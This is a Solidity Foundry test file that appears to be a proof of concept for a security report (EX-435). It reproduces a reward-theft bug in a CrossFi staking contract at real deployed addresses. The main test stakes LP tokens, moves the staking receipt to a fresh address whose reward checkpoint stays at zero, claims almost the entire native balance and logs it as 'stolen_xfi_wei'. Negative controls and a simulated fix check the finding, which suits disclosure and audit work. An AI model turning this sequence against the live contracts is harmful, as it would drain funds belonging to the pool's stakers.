// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

// Fresh EX-435 harness. Uses exact CrossFi runtimes fetched from ABCI height
// 10748935 (see evidence/runtime_*.hex and code_hashes_fresh.json) and exact
// storage slots from evidence/raw_abci_target_lpusd.json / raw_abci_pair_lpusd.json.
// Read-only local Foundry execution; no RPC/key/broadcast involved.

interface Vm {
    function etch(address target, bytes calldata newRuntimeBytecode) external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function load(address target, bytes32 slot) external view returns (bytes32);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function roll(uint256 newHeight) external;
    function warp(uint256 newTimestamp) external;
    function readFile(string calldata path) external view returns (string memory);
    function parseBytes(string calldata s) external pure returns (bytes memory);
}

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IStakingRewardsNative {
    function stake(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function getReward() external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function earned(address account) external view returns (uint256);
    function rewardPerToken() external view returns (uint256);
    function rewardPerTokenStored() external view returns (uint256);
    function periodFinish() external view returns (uint256);
    function lastUpdateTime() external view returns (uint256);
    function rewardRate() external view returns (uint256);
    function rewardsDuration() external view returns (uint256);
    function userRewardPerTokenPaid(address account) external view returns (uint256);
    function rewards(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

contract XAppRewardTheftFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant STAKING_LPUSD = 0xBA9826C84304118bd444EFC6980753aA8083b4A4;
    address constant PAIR_LPUSD = 0xae5BcC1Ef83CC3d3a8f69E9eB5380458eDbC1788;
    address constant ATTACKER = address(0xA11CE);
    address constant FRESH = address(0xB0B);

    uint256 constant PINNED_HEIGHT = 10748935;
    uint256 constant PINNED_TIME = 1789509611;

    // Exact fresh reads at height 10748935 (live_checks.py output)
    uint256 constant LPUSD_TOTAL_SUPPLY = 85076665833395;
    uint256 constant PERIOD_FINISH = 1753784611;
    uint256 constant REWARD_RATE = 8674688143004;
    uint256 constant REWARDS_DURATION = 1728000;
    uint256 constant LAST_UPDATE_TIME = 1753784611;
    uint256 constant REWARD_PER_TOKEN_STORED = 61729294993406982647924909;
    uint256 constant NATIVE_BALANCE = 145502950933785081638;
    uint256 constant PAIR_SUPPLY = 116954370527771;
    address constant OWNER = 0x840ac87F01256245bCD56be53a49445bc4b64eaA;

    // T = floor(NATIVE_BALANCE * 1e18 / RPT)
    uint256 constant T = 2357113441022;
    uint256 constant EXPECTED_EARNED = 145502950933771649672;
    uint256 constant EXPECTED_RESIDUAL = 13431966;

    event log_named_uint(string key, uint256 val);

    function setUp() public {
        vm.roll(PINNED_HEIGHT + 1);
        vm.warp(PINNED_TIME);

        vm.etch(STAKING_LPUSD, vm.parseBytes(vm.readFile("runtime/staking_lpusd.hex")));
        vm.etch(PAIR_LPUSD, vm.parseBytes(vm.readFile("runtime/pair_lpusd.hex")));

        // Exact target storage from raw_abci_target_lpusd.json
        vm.store(STAKING_LPUSD, bytes32(uint256(2)), bytes32(LPUSD_TOTAL_SUPPLY));
        vm.store(STAKING_LPUSD, bytes32(uint256(5)), bytes32(uint256(uint160(OWNER))));
        vm.store(STAKING_LPUSD, bytes32(uint256(6)), bytes32(uint256(1)));
        vm.store(STAKING_LPUSD, bytes32(uint256(7)), bytes32(uint256(0)));
        vm.store(STAKING_LPUSD, bytes32(uint256(8)), bytes32(PERIOD_FINISH));
        vm.store(STAKING_LPUSD, bytes32(uint256(9)), bytes32(REWARD_RATE));
        vm.store(STAKING_LPUSD, bytes32(uint256(10)), bytes32(REWARDS_DURATION));
        vm.store(STAKING_LPUSD, bytes32(uint256(11)), bytes32(LAST_UPDATE_TIME));
        vm.store(STAKING_LPUSD, bytes32(uint256(12)), bytes32(REWARD_PER_TOKEN_STORED));

        // Exact pair lpUSD storage from raw_abci_pair_lpusd.json
        vm.store(PAIR_LPUSD, bytes32(uint256(0)), bytes32(PAIR_SUPPLY));
        vm.store(PAIR_LPUSD, keccak256(abi.encode(STAKING_LPUSD, uint256(1))), bytes32(LPUSD_TOTAL_SUPPLY));
        vm.store(PAIR_LPUSD, bytes32(uint256(5)), bytes32(uint256(uint160(0x3ca837175312070f4E4fF64972a199122Ee03805))));
        vm.store(PAIR_LPUSD, bytes32(uint256(6)), bytes32(uint256(uint160(0x7bBcE15166bBc008EC1aDF9b3D6bbA0602FCE7Ba))));
        vm.store(PAIR_LPUSD, bytes32(uint256(7)), bytes32(uint256(uint160(0x8BD5Fe9286B039cc38d9B63865a8E87736382CCF))));
        vm.store(PAIR_LPUSD, bytes32(uint256(8)), 0x6a78a974000000000004e9aece32fa79ffba000000000000000000000a03be0f);
        vm.store(PAIR_LPUSD, bytes32(uint256(12)), bytes32(uint256(1)));

        vm.deal(STAKING_LPUSD, NATIVE_BALANCE);
        vm.store(PAIR_LPUSD, keccak256(abi.encode(ATTACKER, uint256(1))), bytes32(T));
    }

    function test_pinned_state_matches() public view {
        require(IERC20(PAIR_LPUSD).balanceOf(STAKING_LPUSD) == LPUSD_TOTAL_SUPPLY, "pair balance");
        require(IStakingRewardsNative(STAKING_LPUSD).totalSupply() == LPUSD_TOTAL_SUPPLY, "supply");
        require(IStakingRewardsNative(STAKING_LPUSD).rewardPerTokenStored() == REWARD_PER_TOKEN_STORED, "rpt stored");
        require(IStakingRewardsNative(STAKING_LPUSD).rewardPerToken() == REWARD_PER_TOKEN_STORED, "rpt live");
        require(IStakingRewardsNative(STAKING_LPUSD).periodFinish() == PERIOD_FINISH, "periodFinish");
        require(IStakingRewardsNative(STAKING_LPUSD).rewardRate() == REWARD_RATE, "rate");
        require(IStakingRewardsNative(STAKING_LPUSD).rewardsDuration() == REWARDS_DURATION, "duration");
        require(IStakingRewardsNative(STAKING_LPUSD).lastUpdateTime() == LAST_UPDATE_TIME, "lastUpdate");
        require(IStakingRewardsNative(STAKING_LPUSD).userRewardPerTokenPaid(FRESH) == 0, "fresh paid");
        require(STAKING_LPUSD.balance == NATIVE_BALANCE, "native");
    }

    function test_exploit_transferReceiptToFreshAddress() public {
        uint256 stakingNativeStart = STAKING_LPUSD.balance;
        uint256 attackerLPStart = IERC20(PAIR_LPUSD).balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        IERC20(PAIR_LPUSD).approve(STAKING_LPUSD, T);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).stake(T);
        require(IStakingRewardsNative(STAKING_LPUSD).userRewardPerTokenPaid(ATTACKER) == REWARD_PER_TOKEN_STORED, "paid A");
        require(IStakingRewardsNative(STAKING_LPUSD).earned(ATTACKER) == 0, "earned A");

        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).transfer(FRESH, T);
        require(IStakingRewardsNative(STAKING_LPUSD).userRewardPerTokenPaid(FRESH) == 0, "fresh paid remains 0");
        require(IStakingRewardsNative(STAKING_LPUSD).earned(FRESH) == EXPECTED_EARNED, "earned fresh");

        vm.prank(FRESH);
        IStakingRewardsNative(STAKING_LPUSD).getReward();
        require(FRESH.balance == EXPECTED_EARNED, "payout");
        require(STAKING_LPUSD.balance == stakingNativeStart - EXPECTED_EARNED, "contract balance drop");
        require(STAKING_LPUSD.balance == EXPECTED_RESIDUAL, "residual");

        vm.prank(FRESH);
        IStakingRewardsNative(STAKING_LPUSD).withdraw(T);
        require(IERC20(PAIR_LPUSD).balanceOf(FRESH) == T, "LP recovered");
        require(attackerLPStart == T, "attacker LP start");
        require(IStakingRewardsNative(STAKING_LPUSD).earned(FRESH) == 0, "earned cleared");

        emit log_named_uint("stolen_xfi_wei", EXPECTED_EARNED);
        emit log_named_uint("staking_residual_wei", STAKING_LPUSD.balance);
        emit log_named_uint("lp_recovered", IERC20(PAIR_LPUSD).balanceOf(FRESH));
    }

    function test_negative_control_patchedPaidSync() public {
        vm.prank(ATTACKER);
        IERC20(PAIR_LPUSD).approve(STAKING_LPUSD, T);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).stake(T);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).transfer(FRESH, T);
        require(IStakingRewardsNative(STAKING_LPUSD).earned(FRESH) == EXPECTED_EARNED, "bug reproduced");
        // Simulate a correct _beforeTokenTransfer hook by setting fresh paid = RPT.
        vm.store(STAKING_LPUSD, keccak256(abi.encode(FRESH, uint256(13))), bytes32(REWARD_PER_TOKEN_STORED));
        require(IStakingRewardsNative(STAKING_LPUSD).earned(FRESH) == 0, "patched control must be 0");
        emit log_named_uint("patched_earned", IStakingRewardsNative(STAKING_LPUSD).earned(FRESH));
    }

    function test_negative_control_freshWithNoReceipt() public view {
        require(IStakingRewardsNative(STAKING_LPUSD).balanceOf(FRESH) == 0, "no receipt");
        require(IStakingRewardsNative(STAKING_LPUSD).earned(FRESH) == 0, "no reward without receipt");
    }

    function test_negative_control_transferFromNeedsAllowance() public {
        // Attacker cannot move another holder's receipt without approval; no holder balance is assumed.
        vm.prank(ATTACKER);
        IERC20(PAIR_LPUSD).approve(STAKING_LPUSD, T);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).stake(T);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).transfer(FRESH, T);
        (bool ok,) = STAKING_LPUSD.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", FRESH, address(0xCAFE), T));
        require(!ok, "transferFrom without allowance must revert");
        emit log_named_uint("transferFrom_blocked", 1);
    }

    function testFuzz_receiptTransferRetroactiveReward(uint64 rawT) public {
        uint256 t = 1 + (uint256(rawT) % T);
        vm.store(PAIR_LPUSD, keccak256(abi.encode(ATTACKER, uint256(1))), bytes32(t));
        uint256 expected = t * REWARD_PER_TOKEN_STORED / 1e18;
        vm.prank(ATTACKER);
        IERC20(PAIR_LPUSD).approve(STAKING_LPUSD, t);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).stake(t);
        vm.prank(ATTACKER);
        IStakingRewardsNative(STAKING_LPUSD).transfer(FRESH, t);
        require(IStakingRewardsNative(STAKING_LPUSD).earned(FRESH) == expected, "earned mismatch");
        uint256 before = FRESH.balance;
        vm.prank(FRESH);
        IStakingRewardsNative(STAKING_LPUSD).getReward();
        require(FRESH.balance - before == expected, "paid mismatch");
        vm.prank(FRESH);
        IStakingRewardsNative(STAKING_LPUSD).withdraw(t);
        require(IERC20(PAIR_LPUSD).balanceOf(FRESH) == t, "LP not recovered");
    }
}
